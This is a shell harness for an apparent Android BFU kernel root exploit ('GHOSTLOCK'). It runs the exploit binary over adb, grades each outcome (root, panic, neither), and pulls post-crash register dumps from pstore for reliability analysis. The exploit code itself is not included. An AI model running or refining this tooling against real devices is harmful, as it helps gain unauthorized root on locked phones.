#!/bin/sh
# sample_bfu.sh — BFU exploit 的「环境采样 + 结果定级 + panic 取证」一体脚本
# （2026-10-02 固化；踩过的坑都写在注释里，别再踩）
#
# 为什么存在：原设计把"设备状态"当常量，导致失败只能靠猜。此脚本把
#   [环境指标] -> [点火] -> [结果定级] -> [panic 的 pstore 全栈]
# 串成一条可积累的采样流水线，产出 samples.tsv 供相关性分析。
#
# 用法：
#   sh sample_bfu.sh <样本数> [二进制] [标签前缀]
#
# 定级（verdict）：
#   ROOT           su -c id 返回 uid=0
#   PANIC          bootid 变化（崩溃重启）
#   NOROOT_NOPANIC 既没 root 也没崩（跑完了但没打通）
#   NORUN          进程没能起来（exec 失败 / 脚本丢失等）
#
# 关键陷阱（每条都真实踩过）：
#   * adb 报错（"error: c" / "no devices"）**不能**当 bootid 变化，否则误报 PANIC；
#     只接受 ^[0-9a-f]{8}$。
#   * 写到设备上的文件（脚本、chmod 的 +x 位、二进制）**会被 panic 重启吞掉**
#     （f2fs 元数据没 checkpoint）=> 写完必须 sync，用前必须 ls 确认。
#   * pstore **不需要 root**：shell 属 log 组，dmesg-ramoops-* 是 444，
#     console-ramoops-0 是 system:log 640；SELinux 只挡列目录，按完整路径 cat 可读。

N="${1:-3}"
BIN="${2:-gl146}"
PREFIX="${3:-s}"
EXTRA="${EXTRA:-}"          # 额外环境变量，例：EXTRA="GHOSTLOCK_SETTLE=1"
ADB="adb"

# ⚠️ 安全闸（2026-10-02 事故后加）：每个样本都会真的点火，而点火**可能 panic + 重启设备**。
# 因此默认只允许单样本；要跑多个必须显式确认，避免出现"无人看管的连续重启"。
if [ "$N" -gt 1 ] && [ "$GL_I_AM_WATCHING" != "1" ]; then
  echo "拒绝：一次点 $N 个样本会让设备可能连续 panic+重启。" >&2
  echo "      无人看管时这是事故（2026-10-02 真实发生）。" >&2
  echo "      请逐个交互式跑：sh sample_bfu.sh 1 $BIN $PREFIX" >&2
  echo "      确实要批量且人在场：GL_I_AM_WATCHING=1 再执行。" >&2
  exit 2
fi
echo "[!] 注意：本脚本会真的执行 exploit；每次点火都可能 panic 并重启设备。"
OUT="samples"
TSV="$OUT/samples.tsv"
mkdir -p "$OUT"
[ -f "$TSV" ] || printf 'ts\tbootid\tbin\tverdict\tmemfree_kb\tpgalloc_per_s\tprocs\trun_s\tn_panic_pc\tpanic_pc\tfault\tx0\tx27\n' > "$TSV"

shq()  { MSYS_NO_PATHCONV=1 $ADB shell "$1" 2>&1 | tr -d '\r'; }
bootid() {
  b=$(shq 'cat /proc/sys/kernel/random/boot_id 2>/dev/null' | cut -c1-8)
  case "$b" in [0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f][0-9a-f]) echo "$b" ;; *) echo "" ;; esac
}
pgalloc_rate() {
  a=$(shq 'grep -E "^pgalloc" /proc/vmstat | awk "{s+=\$2} END{print s}"')
  sleep 2
  b=$(shq 'grep -E "^pgalloc" /proc/vmstat | awk "{s+=\$2} END{print s}"')
  [ -n "$a" ] && [ -n "$b" ] && echo $(( (b - a) / 2 )) || echo 0
}
memfree() { shq 'grep -oE "MemFree: *[0-9]+" /proc/meminfo' | grep -oE '[0-9]+'; }
procs()   { shq 'ls /proc | grep -cE "^[0-9]+$"'; }

grab_pstore() {   # $1 = outdir
  for f in dmesg-ramoops-0 dmesg-ramoops-1 console-ramoops-0; do
    MSYS_NO_PATHCONV=1 $ADB shell "cat /sys/fs/pstore/$f 2>/dev/null" > "$1/$f.txt" 2>/dev/null
  done
}

wait_boot() {
  i=0
  while [ $i -lt 30 ]; do
    bc=$(shq 'getprop sys.boot_completed 2>/dev/null')
    [ "$bc" = "1" ] && [ -n "$(bootid)" ] && return 0
    sleep 6; i=$((i+1))
  done
  return 1
}

n=1
while [ $n -le "$N" ]; do
  DIR="$OUT/${PREFIX}${n}"
  mkdir -p "$DIR"
  wait_boot

  MB=$(memfree); RATE=$(pgalloc_rate); PR=$(procs); B0=$(bootid)
  {
    echo "sample=$PREFIX$n bin=$BIN"
    echo "bootid=$B0"
    echo "memfree_kb=$MB"
    echo "pgalloc_per_s=$RATE"
    echo "procs=$PR"
    echo "state=$(shq 'dumpsys user 2>/dev/null | grep -m1 State:')"
    echo "enforce=$(shq 'cat /sys/fs/selinux/enforce')"
    echo "meminfo:"; shq 'grep -E "^MemTotal|^MemFree|^MemAvailable|^Cached|^Slab" /proc/meminfo'
  } > "$DIR/env.txt"
  echo "[$PREFIX$n] env: memfree=${MB}kB pgalloc/s=${RATE} procs=${PR} boot=$B0"

  # 每次重新写脚本并 sync：panic 会把没落盘的东西吞掉
  shq "cd /data/local/tmp && chmod 755 $BIN 2>/dev/null; echo \"GHOSTLOCK_CE=locked GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_MAX_ATTEMPTS=2 GHOSTLOCK_W2_SECOND=realcred GHOSTLOCK_FORCE_W1=1 GHOSTLOCK_CHILD_EXIT_SECS=60 GHOSTLOCK_HANDOFF=magisk $EXTRA setsid nohup ./$BIN >> run_${PREFIX}${n}.log 2>&1 </dev/null &\" > run_${PREFIX}${n}.sh; chmod 755 run_${PREFIX}${n}.sh; sync" >/dev/null
  if ! shq "cd /data/local/tmp && ls run_${PREFIX}${n}.sh >/dev/null 2>&1 && echo ok" | grep -q ok; then
    echo "NORUN" > "$DIR/verdict.txt"; echo "[$PREFIX$n] NORUN (script missing after write)"
    printf '%s\t%s\t%s\tNORUN\t%s\t%s\t%s\t0\t\t\t\t\t\n' "$(date +%H:%M:%S)" "$B0" "$BIN" "$MB" "$RATE" "$PR" >> "$TSV"
    n=$((n+1)); continue
  fi
  shq "cd /data/local/tmp && sh run_${PREFIX}${n}.sh" >/dev/null

  VERDICT="NOROOT_NOPANIC"; T=0; PANIC=0
  while [ $T -lt ${WIN:-150} ]; do
    T=$((T+6)); sleep 6
    B=$(bootid)
    if [ -n "$B" ] && [ "$B" != "$B0" ]; then VERDICT="PANIC"; PANIC=1; break; fi
    if [ "$(shq "cd /data/local/tmp && timeout 4 ./su -c 'echo ROK' </dev/null 2>/dev/null | tail -1")" = "ROK" ]; then
      VERDICT="ROOT"; break
    fi
    A=$(shq 'cd /data/local/tmp && ps -A -o NAME 2>/dev/null | grep -c '"$BIN"'')
    case "$A" in 0) [ $T -gt 20 ] && { VERDICT="NOROOT_NOPANIC"; break; } ;; esac
  done

  MSYS_NO_PATHCONV=1 $ADB pull "/data/local/tmp/run_${PREFIX}${n}.log" "$DIR/run.log" >/dev/null 2>&1
  echo "$VERDICT" > "$DIR/verdict.txt"

  PC=""; FAULT=""; X0=""; X27=""; NPC=0
  if [ "$PANIC" = "1" ]; then
    wait_boot
    grab_pstore "$DIR"
    PC=$(grep -ah "pc : " "$DIR"/dmesg-ramoops-*.txt 2>/dev/null | grep -av cpuidle | head -1 | sed 's/.*pc : //')
    FAULT=$(grep -ah "Unable to handle" "$DIR"/dmesg-ramoops-*.txt 2>/dev/null | head -1 | grep -oE '[0-9a-f]{16}$')
    X0=$(grep -ah "^<4>.*x0 : " "$DIR"/dmesg-ramoops-*.txt 2>/dev/null | head -1 | sed 's/.*x0 : //')
    X27=$(grep -ah "x27: " "$DIR"/dmesg-ramoops-*.txt 2>/dev/null | head -1 | sed 's/.*x27: //' | cut -d' ' -f1)
    NPC=$(grep -ac "pc : rt_mutex_adjust_prio_chain" "$DIR"/dmesg-ramoops-*.txt 2>/dev/null | paste -sd+ | bc 2>/dev/null)
    [ -z "$NPC" ] && NPC=0
  fi
  echo "[$PREFIX$n] => $VERDICT  pc=${PC}  fault=${FAULT}  x0=${X0}"
  printf '%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\n' \
    "$(date +%H:%M:%S)" "$B0" "$BIN" "$VERDICT" "$MB" "$RATE" "$PR" "$T" "$NPC" "$PC" "$FAULT" "$X0" "$X27" >> "$TSV"
  n=$((n+1))
done

echo
echo "=== samples.tsv ==="
cat "$TSV"
